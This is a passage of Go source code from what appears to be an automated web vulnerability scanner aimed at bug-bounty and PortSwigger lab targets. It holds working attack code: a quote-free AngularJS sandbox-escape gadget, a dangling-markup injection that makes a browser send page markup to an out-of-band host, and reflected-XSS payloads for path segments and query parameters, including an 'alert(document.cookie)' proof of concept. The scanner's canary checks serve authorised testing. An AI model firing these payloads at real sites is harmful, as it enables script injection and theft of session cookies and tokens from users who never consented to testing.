		execNote = fmt.Sprintf(" The %s math probe confirmed this value IS live-evaluated as an AngularJS template "+
			"expression (rendered as %q, not left as literal text) -- proof of client-side template injection. The "+
			"specific sandbox-escape gadget tried here did not independently confirm full code execution (a "+
			"different AngularJS version, a CSP blocking Function construction, or a patched sandbox are common "+
			"reasons) -- but CSTI itself is already proven; manual follow-up with a version-specific gadget is "+
			"recommended.", angularCSTIMathProbe, angularCSTIMathResult)
	}

	f := Finding{
		Title:    "Client-Side Template Injection (AngularJS) confirmed via location.hash (DOM-based)",
		Severity: severity, Exploited: exploited,
		Description: fmt.Sprintf("Loading %s#%s in a real browser rendered the literal text %q as the COMPUTED value "+
			"%q -- this page runs AngularJS and evaluates its URL fragment (location.hash), which is NEVER sent to "+
			"the server, as a live {{...}} template expression. This is a pure client-side/DOM-based vulnerability: "+
			"no server-side fix (escaping, a WAF rule, ...) can ever see or block this value at all.%s",
			pageURL, angularCSTIMathProbe, angularCSTIMathProbe, angularCSTIMathResult, execNote),
		Evidence:   fmt.Sprintf("#%s rendered as visible page text %q", angularCSTIMathProbe, angularCSTIMathResult),
		URL:        execURL.String(),
		Screenshot: screenshot,
	}
	if onFinding != nil {
		onFinding(f)
	}
	return []Finding{f}
}

// charCodesCSV renders s as a comma-separated list of decimal character
// codes ("120,61,97,...") -- the quote-free way to reconstruct a string
// via String.fromCharCode(...), needed by angularSandboxEscapeNoStrings
// below since it can never embed s as a normal quoted string literal.
func charCodesCSV(s string) string {
	codes := make([]string, len(s))
	for i := 0; i < len(s); i++ {
		codes[i] = strconv.Itoa(int(s[i]))
	}
	return strings.Join(codes, ",")
}

// angularSandboxEscapeNoStrings builds Gareth Heyes/PortSwigger
// Research's own documented AngularJS 1.4.x/1.5.x order-by-filter
// sandbox escape ("DOM based AngularJS sandbox escapes",
// portswigger.net/research/dom-based-angularjs-sandbox-escapes),
// adapted to use ZERO quote characters: [].join() stands in for a
// quoted ” empty string (both return "") purely so this never needs a
// literal quote character to reach String.prototype via .constructor --
// verified live (2026-09-25) against PortSwigger Web Security
// Academy's own "without strings" lab instance, whose app HTML-entity-
// encodes every literal quote before it reaches a live JS context,
// which would otherwise neutralize the quoted original.
//
// How it works: (1) String.prototype.charAt gets overwritten with
// Array.prototype.join -- AngularJS's OWN internal sandbox validation
// (ensureSafeMemberName, the code that normally rejects a "constructor"
// identifier) relies on calling .charAt() on candidate identifiers, so
// corrupting it blinds that check; (2) the (now-blind) orderBy filter
// is called with a dynamically-built code string as its sort-key
// expression -- orderBy evaluates that string as a live Angular
// expression once per array element, and an ASSIGNMENT expression
// (x=<code>) executes <code> as a side effect of computing its own
// right-hand side.
//
// codeCharCodesCSV should be charCodesCSV(actualJSCodeToRun).
func angularSandboxEscapeNoStrings(codeCharCodesCSV string) string {
	return "x={y:[].join().constructor.prototype}; x.y.charAt=[].join; [1]|orderBy:[].join().constructor.fromCharCode(" + codeCharCodesCSV + ")"
}

// angularSandboxEscapeNoStringsAlertGadget builds the complete
// extra-query-parameter-NAME gadget whose real, observable side effect
// is a genuine alert() dialog -- see xssverify.Verifier.ConfirmAlertDialog's
// own doc comment for exactly why this, not a window-flag assignment,
// is this technique's only working execution-proof mechanism: found
// live (2026-09-25) that AngularJS's expression evaluator lets
// `alert(...)` resolve and fire as a bare global function CALL even
// with its sandbox otherwise still active (the same fallback a real
// attacker's alert(document.cookie) would rely on), but rejects a plain
// assignment to ANY identifier -- window-qualified or bare -- the exact
// same way, so ExecutionScriptJS/ExecutionScriptJSBareGlobal's own
// window[flag]=true shape can never be observed here even though real
// code execution genuinely happened.
//
// The alert call is wrapped as a computed member access
// ("x[alert(...)]"). Why: with charAt corrupted, the lexer hands the
// WHOLE re-parsed text to AngularJS's code generator as one identifier,
// which pastes it verbatim into the generated function in four places
// -- "v5=s.<text>;", "v2=l.<text>;", "ensureSafeObject(v3.<text>,text)"
// and "v0=v3.<text>=v1;". The older "x=alert(...)" shape turned the
// last one into "v3.x=alert(...)=v1" -- an assignment to a call, which
// old V8 tolerated (alert ran, then a runtime ReferenceError) but
// current Chrome rejects as an early SyntaxError ("Invalid left-hand
// side in assignment"), so the whole function never compiled and
// alert() never fired (verified 2026-11-25 by capturing the generated
// source). "x[alert(...)]" is valid JavaScript in all four positions
// and still calls alert() when the getter runs.
//
// token is embedded as a DECIMAL number literal rather than a quoted --
// or even a quote-free fromCharCode-reconstructed -- string: a number
// needs no quoting at all, sidestepping a second, nested level of
// fromCharCode entirely. It must be decimal: AngularJS's own expression
// lexer has no hex-literal support, so the earlier "0x<token>" form
// lexed as the number 0 followed by an identifier, the whole re-parsed
// expression was a parse error, alert() never fired, and a real,
// exploitable sandbox escape was reported as Exploited:false. The value
// is kept below 2^53 so JavaScript prints it back exactly.
func angularSandboxEscapeNoStringsAlertGadget(token string) (gadgetName, expectedMessage string, err error) {
	n, err := strconv.ParseUint(token, 16, 64)
	if err != nil {
		return "", "", err
	}
	n %= 1 << 53 // exact as a JS number
	expectedMessage = strconv.FormatUint(n, 10)
	alertCall := "x[alert(" + expectedMessage + ")]"
	return angularSandboxEscapeNoStrings(charCodesCSV(alertCall)), expectedMessage, nil
}

// testAngularCSTINoStrings covers PortSwigger Web Security Academy's
// "Reflected XSS with AngularJS sandbox escape without strings" lab: a
// fundamentally different injection CHANNEL from testAngularCSTI/
// testAngularCSTIHash above -- this app echoes every QUERY PARAMETER
// NAME it sees (not any parameter's VALUE) through $parse(name)(scope),
// live-evaluating whatever expression the name itself spells out.
// Found live: {{7*7}} placed in a parameter'S VALUE never evaluates
// here at all (it's stored as an inert plain string, only rendered via
// a SEPARATE, already-compiled {{value}} binding that never re-
// compiles a string it displays) -- but a parameter NAMED "7*7"
// evaluates immediately and renders "49". This also means the "no
// strings" constraint (this app HTML-entity-encodes literal quote
// characters) applies to parameter NAMES exactly as it does to values,
// which is exactly what angularSandboxEscapeNoStrings above is built to
// route around entirely, quotes or no quotes -- so this single check
// covers the constrained lab as directly as an unconstrained one would
// be.
func testAngularCSTINoStrings(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	if verifier == nil {
		return nil
	}
	body, _, _, err := fetch(ctx, client, http.MethodGet, pageURL, nil, "")
	if err != nil || !angularAppRe.MatchString(body) {
		return nil
	}
	u, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}

	probeVals := url.Values{}
	for k, v := range u.Query() {
		probeVals[k] = v
	}
	probeVals.Set(angularCSTIMathProbeRaw, "1")
	probeURL := *u
	probeURL.RawQuery = probeVals.Encode()
	if onAttempt != nil {
		onAttempt("trying AngularJS client-side template injection probe as an EXTRA query parameter's NAME at " + probeURL.String())
	}
	if !verifier.ConfirmTextRendered(ctx, probeURL.String(), angularCSTIMathResult) {
		return nil
	}

	// Same false-positive guard testAngularCSTI applies -- see its own
	// doc comment: re-render with a harmless, non-numeric parameter NAME
	// and confirm "49" does NOT already appear before trusting the probe.
	baselineVals := url.Values{}
	for k, v := range u.Query() {
		baselineVals[k] = v
	}
	baselineVals.Set("bbtoolcstibaseline"+randomMarker(), "1")
	baselineURL := *u
	baselineURL.RawQuery = baselineVals.Encode()
	if onAttempt != nil {
		onAttempt("checking baseline rendering (harmless placeholder parameter name, no CSTI probe) before trusting the math-probe match")
	}
	if verifier.ConfirmTextRendered(ctx, baselineURL.String(), angularCSTIMathResult) {
		return nil
	}

	token := xssverify.NewToken()
	gadgetName, expectedMessage, err := angularSandboxEscapeNoStringsAlertGadget(token)
	if err != nil {
		return nil
	}
	execVals := url.Values{}
	for k, v := range u.Query() {
		execVals[k] = v
	}
	execVals.Set(gadgetName, "1")
	execURL := *u
	execURL.RawQuery = execVals.Encode()
	if onAttempt != nil {
		onAttempt("confirmed CSTI via an extra query parameter's name -- re-verifying full sandbox-escape execution at " + execURL.String())
	}
	confirmedExec := verifier.ConfirmAlertDialog(ctx, execURL.String(), expectedMessage)
	var screenshot []byte

	severity, exploited, execNote := SeverityMedium, false, ""
	if confirmedExec {
		severity, exploited = SeverityCritical, true
		execNote = " Independently re-verified: the quote-free String.prototype.charAt/orderBy sandbox-escape gadget " +
			"actually EXECUTED arbitrary JavaScript -- a real alert() dialog fired carrying this attempt's own unique " +
			"token, unmistakable proof of genuine code execution -- and it works even when the application blocks " +
			"every quote character."
	} else {
		execNote = fmt.Sprintf(" The %s math probe (sent as a query parameter NAME, not a value) confirmed this "+
			"application evaluates parameter names as live AngularJS template expressions (rendered as %q) -- proof "+
			"of client-side template injection. The specific sandbox-escape gadget tried here did not independently "+
			"confirm full code execution (a different AngularJS version or a patched sandbox are common reasons) -- "+
			"but CSTI itself is already proven; manual follow-up with a version-specific gadget is recommended.",
			angularCSTIMathProbeRaw, angularCSTIMathResult)
	}

	f := Finding{
		Title:    "Client-Side Template Injection (AngularJS) confirmed via query parameter NAME",
		Severity: severity, Exploited: exploited,
		Description: fmt.Sprintf("Adding an extra query parameter named %s (value irrelevant) to %s and loading it in a "+
			"real browser rendered the literal text %q as the COMPUTED value %q -- this application evaluates every "+
			"query parameter's NAME (not its value) as a live AngularJS expression, parsed directly (not via {{...}} "+
			"interpolation). This is a different injection channel from a normal reflected-value CSTI: escaping/"+
			"validating parameter VALUES does nothing here, since the vulnerable data is the parameter NAME itself.%s",
			angularCSTIMathProbeRaw, pageURL, angularCSTIMathProbeRaw, angularCSTIMathResult, execNote),
		Evidence:   fmt.Sprintf("query parameter name %s rendered as visible page text %q", angularCSTIMathProbeRaw, angularCSTIMathResult),
		URL:        execURL.String(),
		Screenshot: screenshot,
	}
	if onFinding != nil {
		onFinding(f)
	}
	return []Finding{f}
}

// danglingMarkupProbeShape returns the plain-HTML-text-context dangling-
// markup payload shape used both for the cheap static pre-filter and
// the real OOB attempt: an <img src="..."> attribute deliberately left
// UNTERMINATED (no closing quote, no closing tag) -- a real browser's
// HTML parser, finding no closing quote on the same line, keeps
// consuming every subsequent byte of the page's own raw markup as part
// of that one attribute's value, right up to the next literal '"' it
// finds anywhere later in the document (commonly a later attribute
// value elsewhere on the page) -- then issues a real GET request for
// the resulting (now very long) "URL". host is embedded first, so the
// resulting request's own path always starts with /host-owner-chosen
// content immediately, before any of the page's own later markup gets
// swept up into it.
func danglingMarkupProbeShape(hostAndPath string) string {
	return `<img src="` + hostAndPath + `?`
}

// danglingMarkupBreakoutPrefixes are the breakout-prefix variants tried
// for every candidate parameter, mirroring every OTHER technique in
// this package (see payloadVariants above): the bare shape (no prefix)
// covers a plain HTML-text-context reflection, while `">`/`'>` cover
// PortSwigger's own classic dangling-markup scenario where the
// reflection point lands INSIDE an already-open, quoted HTML attribute
// rather than standalone tag context -- there, the payload needs its
// own leading `">`/`'>` to first break out of that attribute before
// `<img src="...` can be parsed as a real tag at all; without a
// breakout prefix, the bare shape just sits inertly as more quoted
// attribute-value text and the browser's parser never even reaches an
// unterminated attribute of its own. Found live as a real coverage gap:
// this function originally only ever tried the bare shape.
var danglingMarkupBreakoutPrefixes = []string{"", `">`, `'>`}

// testDanglingMarkup covers PortSwigger Web Security Academy's
// "Exploiting dangling markup to steal data" lab category: a page
// whose reflected-parameter sink is genuinely unescaped (this
// project's own base HTML-text-context payloadVariant would normally
// catch that directly), but where the standard follow-up -- an actual
// <script>/on*= execution probe -- is blocked by something this
// project can't itself defeat (a strict CSP with no 'unsafe-inline',
// an input filter that specifically strips "<script"/"on=" but leaves
// a bare, unterminated attribute completely untouched). Dangling
// markup needs NO script execution at all: the browser's own HTML
// parser doing exactly what the spec says with malformed markup is
// the entire "exploit" -- so it remains a real, provable bug even on a
// target that has genuinely defeated every other technique in this
// package.
//
// Only ever attempted when BOTH confirmer and verifier are non-nil:
// this is the one technique in this package whose actual proof can
// only ever arrive out-of-band (a real network request a real browser
// makes as a SIDE EFFECT of parsing malformed markup, observed by a
// real OOB provider -- see xssverify.VisitForSideEffect and oob.
// Confirmer's own doc comments) -- no plain-HTTP-client or in-page
// signal can ever prove this technique actually fired the way
// xssverify's other Confirm* methods do for a normal execution probe.
// No OOB provider configured (the common case when Burp isn't
// running) or no verifier available means zero behavior change,
// exactly like ssrf's testBlindOOB/log4shell/wpxmlrpc's identical
// nil-short-circuit.
//
// A cheap, plain-HTTP-client pre-filter runs FIRST, for every
// candidate parameter AND every breakout-prefix variant independently
// (see danglingMarkupBreakoutPrefixes above), before ever attempting
// the real, expensive (real browser navigation + a real OOB provider's
// own multi-second wait) technique: reflecting a THROWAWAY probe
// payload shaped exactly like the real dangling-markup attempt, fully
// unescaped, is checked via a single ordinary GET -- a page that
// HTML-escapes quotes/angle-brackets here can never be vulnerable to
// dangling markup either (exactly the same "<"/">"/'"' escaping that
// would defeat this project's own tag-based variants also defeats an
// unterminated <img> attribute), so this avoids ever paying the real
// OOB round-trip's cost against a parameter/variant that plainly can't
// work -- only a variant that passes its OWN pre-filter ever proceeds
// to the real OOB attempt, so this doesn't multiply the expensive wait
// against every context a given parameter might not actually be in.
//
// The real payload's own canary is a fresh random token placed at the
// very START of the captured request path (immediately after the OOB
// host, before the dangling, unclosed quote) -- so a genuinely
// confirmed interaction's own request path always begins with it,
// regardless of whatever real page content the browser's parser swept
// up afterward as a side effect of following the unterminated
// attribute all the way to the document's next literal quote. This
// project checks and reports ONLY that this canary specifically
// arrived -- proving the technique's MECHANISM genuinely fired in a
// real browser -- and deliberately never inspects, stores, or reports
// anything else a real interaction's own captured path might also
// contain, so this can never itself become a vector for exfiltrating
// a real secret the target page happens to render after the injection
// point.
func testDanglingMarkup(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, confirmer oob.Confirmer, onAttempt func(string), onFinding func(Finding)) []Finding {
	if confirmer == nil || verifier == nil {
		return nil
	}
	u, err := url.Parse(pageURL)
	if err != nil || u.RawQuery == "" {
		return nil
	}

	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxParamsPerURL {
		names = names[:maxParamsPerURL]
	}

	oobAttempts := 0
	for _, name := range names {
		if ctx.Err() != nil {
			return nil
		}
		for _, prefix := range danglingMarkupBreakoutPrefixes {
			if ctx.Err() != nil {
				return nil
			}
			if oobAttempts >= maxDanglingMarkupOOBAttempts {
				return nil
			}

			preFilterMarker := "bbtooldm" + randomMarker()
			preFilterPayload := prefix + danglingMarkupProbeShape(preFilterMarker)
			probeVals := url.Values{}
			for k, v := range vals {
				probeVals[k] = v
			}
			probeVals.Set(name, preFilterPayload)
			probeURL := *u
			probeURL.RawQuery = probeVals.Encode()

			body, _, _, err := fetch(ctx, client, http.MethodGet, probeURL.String(), nil, "")
			if err != nil || !strings.Contains(body, preFilterPayload) {
				continue // escaped/stripped here -- a real unterminated attribute could never survive either, for THIS variant
			}

			var testURL string
			canary := "bbtooldm" + randomMarker()
			oobAttempts++
			confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
				if onAttempt != nil {
					onAttempt("trying dangling markup injection via real OOB callback in query param " + name)
				}
				execVals := url.Values{}
				for k, v := range vals {
					execVals[k] = v
				}
				execVals.Set(name, prefix+danglingMarkupProbeShape("http://"+host+"/"+canary))
				execURL := *u
				execURL.RawQuery = execVals.Encode()
				testURL = execURL.String()
				if !verifier.VisitForSideEffect(ctx, testURL) {
					return fmt.Errorf("could not navigate a real browser to %s", testURL)
				}
				return nil
			})
			if err != nil || !confirmed || !strings.Contains(detail, canary) {
				// A real interaction that arrived but doesn't contain THIS
				// attempt's own canary (a coincidental unrelated Collaborator
				// hit, or a captured path truncated before reaching it) must
				// never be mistaken for proof of this specific technique --
				// see this function's own doc comment.
				continue
			}

			f := Finding{
				Title:    "Dangling markup injection confirmed via real OOB callback in query parameter " + name,
				Severity: SeverityCritical, Exploited: true,
				Description: fmt.Sprintf("Submitting %s=%s to %s -- a deliberately unterminated <img src=\"...\"> attribute, "+
					"with no closing quote and no closing tag -- and loading it in a real browser caused that browser's own "+
					"HTML parser to keep consuming every subsequent byte of this page's raw markup as part of that one "+
					"attribute's value, all the way to the next literal quote character it found later in the document, then "+
					"issue a real network request for the resulting URL. This is proven via a real, independently-observed "+
					"OOB interaction whose own request path began with this scan's own random canary -- confirming the "+
					"technique's mechanism genuinely fired in a real browser, without this scan ever inspecting or reporting "+
					"whatever additional real page content the browser's parser may have captured alongside it. This "+
					"technique needs NO script execution at all, so it remains exploitable even against a target that fully "+
					"blocks every other XSS technique in this package (a strict CSP, an on*=/<script filter): if this page "+
					"ever renders a real secret (a CSRF token, a session identifier, another user's data) anywhere AFTER this "+
					"injection point in its raw markup, an attacker-controlled server would receive it the exact same way "+
					"this scan's own canary just was.",
					name, prefix+danglingMarkupProbeShape("http://<attacker-controlled-host>/<canary>"), pageURL),
				Evidence: fmt.Sprintf("Real OOB interaction's own request path began with this scan's canary %q", canary),
				URL:      testURL,
			}
			if onFinding != nil {
				onFinding(f)
			}
			return []Finding{f}
		}
	}
	return nil
}

// execPayloadFor derives every real, minimal execution-probe candidate
// for an already-heuristically-confirmed payload: the same string, with
// its inert fake tag(marker) swapped for each of
// xssverify.ExecutionScriptCandidates' own probe shapes in turn --
// every payloadVariants entry using this ends with tag(marker) (see the
// table above), so this substitution works for the plain text-context
// variant, both attribute-breakout variants, and the script-context-
// breakout variant uniformly (its own leading "</script>" is left
// untouched: it's what triggers the breakout in the first place, not
// part of the marker itself).
//
// Multiple candidates, not just xssverify.ExecutionScript's default
// <script> shape, for the exact same reason storedxss's own
// deriveExecPayloads does (see its doc comment for the live incident
// that made this necessary): a target's output filter commonly targets
// ONE recognizable dangerous shape -- most often literally "<script"
// -- while leaving every other tag/event-handler shape completely
// unchecked. DVWA's own "High" security level for reflected XSS is a
// concrete, confirmed-live example (github.com/digininja/DVWA/blob/
// master/vulnerabilities/xss_r/source/high.php: the exact same
// `preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', ”, ...)` regex
// already found on the stored-XSS side) -- a <script>-shaped exec
// probe gets silently stripped there even though the underlying
// reflection is 100% real and unescaped, and an <img onerror>/<svg
// onload> probe proves the exact same bug cleanly. The technique
// generalizes to any filter shaped this way, not just that one target.
func execPayloadFor(payload, marker string) []string {
	tagged := tag(marker)
	candidates := xssverify.ExecutionScriptCandidates(marker)
	out := make([]string, len(candidates))
	for i, c := range candidates {
		out[i] = strings.Replace(payload, tagged, c, 1)
	}
	return out
}

// humanAlertPayload returns payload with bbtool's own internal, invisible
// detection marker (tag(marker)/jsMarker(marker)/jsMarkerNoParens(marker) --
// every payloadVariants entry's build() ends with exactly one of these
// three) swapped for a real, classic alert(document.cookie)-based call a
// HUMAN can paste into their OWN browser and actually watch fire --
// bbtool's own automated confirmation deliberately never uses a real
// alert() (see xssverify.ExecutionScript's own doc comment: a native
// dialog blocks further CDP calls to the tab, so it uses a silent
// window-flag assignment instead), but that constraint is about bbtool's
// OWN headless automation, not about what a person manually verifies
// with afterward. A silent flag assignment alone is indistinguishable
// from "nothing happened" when pasted by hand -- a real alert() popup is
// the unambiguous, industry-standard proof a bug bounty report (or a
// PortSwigger Academy lab's own "solved" detection, which specifically
// watches for a real alert()/print() call) expects. jsMarkerNoParens has
// no working parenthesis-free way to display document.cookie's actual
// VALUE (a tagged template literal only ever receives the raw template
// strings as its first argument, never the interpolated value, and
// alert() only ever reads its first argument) -- alert`${document.cookie}`
// still genuinely calls the real window.alert function with no
// parentheses at all, which is what a parentheses-stripping filter's own
// bypass needs to prove, even though the dialog it pops won't show the
// cookie text itself.
func humanAlertPayload(payload, marker string) string {
	if strings.Contains(payload, tag(marker)) {
		return strings.Replace(payload, tag(marker), "<img src=x onerror=alert(document.cookie)>", 1)
	}
	if strings.Contains(payload, jsMarker(marker)) {
		return strings.Replace(payload, jsMarker(marker), "alert(document.cookie)", 1)
	}
	if strings.Contains(payload, jsMarkerNoParens(marker)) {
		return strings.Replace(payload, jsMarkerNoParens(marker), "alert`${document.cookie}`", 1)
	}
	return payload
}

// severityForExecution reports the (severity, exploited) pair for a
// candidate the source-level heuristic already confirmed, based on
// whether real headless execution was ALSO independently confirmed.
// See the package doc comment for why this distinction matters: a
// bare unescaped reflection proves the sink doesn't HTML-escape input
// (a real bug, worth reporting either way), but only an actual
// observed execution proves a real browser would run attacker script
// there right now.
func severityForExecution(confirmedExec bool) (severity string, exploited bool) {
	if confirmedExec {
		return SeverityCritical, true
	}
	return SeverityMedium, false
}

// reflectedTitle returns a finding's title for a reflected-XSS match,
// honestly distinguishing a real, headless-browser-OBSERVED execution
// from a mere unescaped-reflection floor (execution attempted but not
// observed, or no verifier/navigable page available to attempt it at
// all). Only an observed execution may carry the word "confirmed";
// every other case is explicitly labeled "unconfirmed -- reflected
// unescaped, execution not observed" so a structural-reflection floor
// can never masquerade as a proven XSS in the title the way it used to.
func reflectedTitle(confirmedExec bool, via string) string {
	if confirmedExec {
		return "Reflected Cross-Site Scripting (XSS) confirmed via " + via
	}
	return "Reflected XSS (unconfirmed -- reflected unescaped, execution not observed) via " + via
}

// executionNote is appended to a finding's Description, explaining
// which of the two confirmation levels above actually applied.
func executionNote(confirmedExec bool) string {
	if confirmedExec {
		return " Independently re-verified in a real headless browser: replaying this exact injection with a minimal, " +
			"safe execution probe in place of the harmless marker tag actually EXECUTED JavaScript in the page (confirmed " +
			"via real DOM/window state, not just text matching) -- this is a fully proven, real exploit."
	}
	return " This has NOT been independently confirmed to execute in a real browser: the harmless marker tag survived " +
		"unescaped, but re-verification with a real execution probe did not observe it run (a Content-Security-Policy " +
		"blocking inline scripts is the most common reason, but a headless-browser check being unavailable in this " +
		"environment, or a context this heuristic can't fully model, are others). Unescaped user input in HTML is still " +
		"a real bug worth fixing regardless -- but treat this as unconfirmed until manually verified."
}

// testPathSegments covers reflected XSS delivered as a raw URL PATH
// component rather than a query-string parameter or form field --
// e.g. HackerOne #1051373 (Reddit: /verification/<payload>) and
// #766633 (Pixiv: /en/<payload>), where a route segment (often one a
// server-side router treats as a free-form value -- a username, a
// locale code, a verification token slot) gets echoed into the page
// (an error message quoting the unmatched path, a "did you mean"
// suggestion, a breadcrumb) without HTML-escaping it. testQueryParams
// and testForm never touch the path itself, so a target with zero
// query parameters and no forms on a given page -- both true for a
// bare "page not found"-style route -- previously got no reflected-XSS
// coverage at all. One segment is replaced with the payload at a time
// (bounded to maxPathSegmentsXSS), leaving every other segment
// untouched, so the request still resolves to something close to a
// real route instead of an arbitrary path this project can't reason
// about.
func testPathSegments(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.Path == "" || u.Path == "/" {
		return nil
	}
	segments := strings.Split(strings.Trim(u.Path, "/"), "/")
	if len(segments) == 0 {
		return nil
	}
	if len(segments) > maxPathSegmentsXSS {
		segments = segments[:maxPathSegmentsXSS]
	}

	var out []Finding
	for i := range segments {
		// pending holds the first confirmed-but-NOT-execution-proven
		// finding for this segment (Medium/Exploited:false) -- kept
		// aside rather than appended immediately so a LATER variant in
		// the table (payloadVariants is ordered weakest-mechanism-first:
		// a bare tag with no execution mechanism at all comes before
		// event-handler-bearing variants like the autofocus/SVG-animate
		// ones) still gets a real chance to find genuine execution proof
		// for this same segment. Found live (2026-09-24): the original
		// "break on first confirm" logic meant a bare, inert tag
		// confirming FIRST permanently starved every later, potentially
		// stronger variant from ever being tried at all -- silently
		// under-reporting Critical/Exploited:true as Medium/false when
		// the SAME segment was, in fact, genuinely exploitable via a
		// later variant.
		var pending *Finding
		for _, variant := range payloadVariants {
			if ctx.Err() != nil {
				if pending != nil {
					out = append(out, *pending)
					if onFinding != nil {
						onFinding(*pending)
					}
				}
				return out
			}
			marker := randomMarker()
			payload := variant.build(marker)

			// testURL.Path holds the DECODED path -- url.URL.String()
			// computes the actual escaped request path from it (since
			// RawPath is left empty), so the payload goes in verbatim
			// here, unescaped; pre-escaping it first (as an earlier
			// version of this code did via url.PathEscape) would double-
			// encode every "%" the escaping itself introduces.
			testSegments := make([]string, len(segments))
			copy(testSegments, segments)
			testSegments[i] = payload
			testURL := *u
			testURL.Path = "/" + strings.Join(testSegments, "/")
			testURL.RawPath = ""

			if onAttempt != nil {
				onAttempt("trying reflected-XSS payload (" + variant.name + ") in path segment " + fmt.Sprint(i+1) + " at " + testURL.String())
			}
			respBody, contentType, raw, err := fetch(ctx, client, http.MethodGet, testURL.String(), nil, "")
			if err != nil {
				continue
			}
			if variant.confirm(respBody, contentType, payload) {
				var confirmedExec bool
				var screenshot []byte
				for _, execPayload := range variant.execPayload(payload, marker) {
					execSegments := make([]string, len(segments))
					copy(execSegments, segments)
					execSegments[i] = execPayload
					execURL := *u
					execURL.Path = "/" + strings.Join(execSegments, "/")
					execURL.RawPath = ""
					if onAttempt != nil {
						onAttempt("re-verifying reflected-XSS in path segment " + fmt.Sprint(i+1) + " with a real headless browser at " + execURL.String())
					}
					if confirmedExec, screenshot = verifier.ConfirmGET(ctx, execURL.String(), marker); confirmedExec {
						break
					}
				}
				if variant.requireExecProof && !confirmedExec {
					continue // static match too weak on its own for this variant -- see its own doc comment
				}
				severity, exploited := severityForExecution(confirmedExec)
				desc := fmt.Sprintf("Requesting %s (path segment %d replaced with %s) returned that exact tag verbatim, "+
					"unescaped, in the HTML response (%s) -- the server reflects this path segment into the page (an error "+
					"message, a breadcrumb, a \"did you mean\" suggestion) without HTML-escaping it.%s",
					testURL.String(), i+1, payload, variant.name, executionNote(confirmedExec))
				if exploited {
					pocSegments := make([]string, len(segments))
					copy(pocSegments, segments)
					pocSegments[i] = humanAlertPayload(payload, marker)
					pocURL := *u
					pocURL.Path = "/" + strings.Join(pocSegments, "/")
					pocURL.RawPath = ""
					desc += " Manual PoC (paste into your own browser -- a real alert() popup confirms it): " + pocURL.String()
				}

				f := Finding{
					Title:    reflectedTitle(confirmedExec, "URL path segment"),
					Severity: severity, Exploited: exploited,
					Description: desc,
					Evidence:    testURL.Path,
					URL:         testURL.String(), RawRequest: raw,
					Screenshot: screenshot,
				}
				if exploited {
					out = append(out, f)
					if onFinding != nil {
						onFinding(f)
					}
					pending = nil
					break // genuine execution proof is the strongest possible result -- stop here
				}
				if pending == nil {
					pending = &f // remember the first weak match, keep trying for something stronger
				}
			}
		}
		if pending != nil {
			out = append(out, *pending)
			if onFinding != nil {
				onFinding(*pending)
			}
		}
	}
	return out
}

func testQueryParams(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || u.RawQuery == "" {
		return nil
	}
	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxParamsPerURL {
		names = names[:maxParamsPerURL]
	}

	var out []Finding
	for _, name := range names {
		// See testPathSegments' identical "pending" variable for why:
		// don't stop trying variants at the first weak (non-exec-
		// confirmed) match -- a later, event-handler-bearing variant may
		// still find genuine execution proof for this same param.
		var pending *Finding
		for _, variant := range payloadVariants {
			if ctx.Err() != nil {
				if pending != nil {
					out = append(out, *pending)
					if onFinding != nil {
						onFinding(*pending)
					}
				}
				return out
			}
			marker := randomMarker()
			payload := variant.build(marker)
			testVals := url.Values{}
			for k, v := range vals {
				testVals[k] = v
			}
			testVals.Set(name, payload)
			testURL := *u
			testURL.RawQuery = testVals.Encode()

			if onAttempt != nil {
				onAttempt("trying reflected-XSS payload (" + variant.name + ") in query param " + name + " at " + u.String())
			}
			respBody, contentType, raw, err := fetch(ctx, client, http.MethodGet, testURL.String(), nil, "")
			if err != nil {
				continue
			}
			if variant.confirm(respBody, contentType, payload) {
				var confirmedExec bool
				var screenshot []byte
				for _, execPayload := range variant.execPayload(payload, marker) {
					execVals := url.Values{}
					for k, v := range vals {
						execVals[k] = v
					}
					execVals.Set(name, execPayload)
					execURL := *u
					execURL.RawQuery = execVals.Encode()
					if onAttempt != nil {
						onAttempt("re-verifying reflected-XSS in query param " + name + " with a real headless browser at " + execURL.String())
					}
					if confirmedExec, screenshot = verifier.ConfirmGET(ctx, execURL.String(), marker); confirmedExec {
						break
					}
				}
				if variant.requireExecProof && !confirmedExec {
					continue // static match too weak on its own for this variant -- see its own doc comment
				}
				severity, exploited := severityForExecution(confirmedExec)
				desc := fmt.Sprintf("Submitting %s=%s to %s returned that exact tag verbatim, unescaped, in the HTML "+
					"response (%s) -- the server reflects this parameter into the page without HTML-escaping it.%s",
					name, payload, u.String(), variant.name, executionNote(confirmedExec))
				if exploited {
					pocVals := url.Values{}
					for k, v := range vals {
						pocVals[k] = v
					}
					pocVals.Set(name, humanAlertPayload(payload, marker))
					pocURL := *u
					pocURL.RawQuery = pocVals.Encode()
					desc += " Manual PoC (paste into your own browser -- a real alert() popup confirms it): " + pocURL.String()
				}

				f := Finding{
					Title:    reflectedTitle(confirmedExec, "query parameter "+name),
					Severity: severity, Exploited: exploited,
					Description: desc,
					Evidence:    name + "=" + payload,
					URL:         u.String(), RawRequest: raw,
					Screenshot: screenshot,
				}
				if exploited {
					out = append(out, f)
					if onFinding != nil {
						onFinding(f)
					}
					pending = nil
					break
				}
				if pending == nil {
					pending = &f
				}
			}
		}
		if pending != nil {
			out = append(out, *pending)
			if onFinding != nil {
				onFinding(*pending)
			}
		}
	}
	return out
}

func testForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	var testableFields []string
	// baselineRealistic and baselineSparse are the TWO bystander-field
	// strategies tried for every field+payload combination below (see
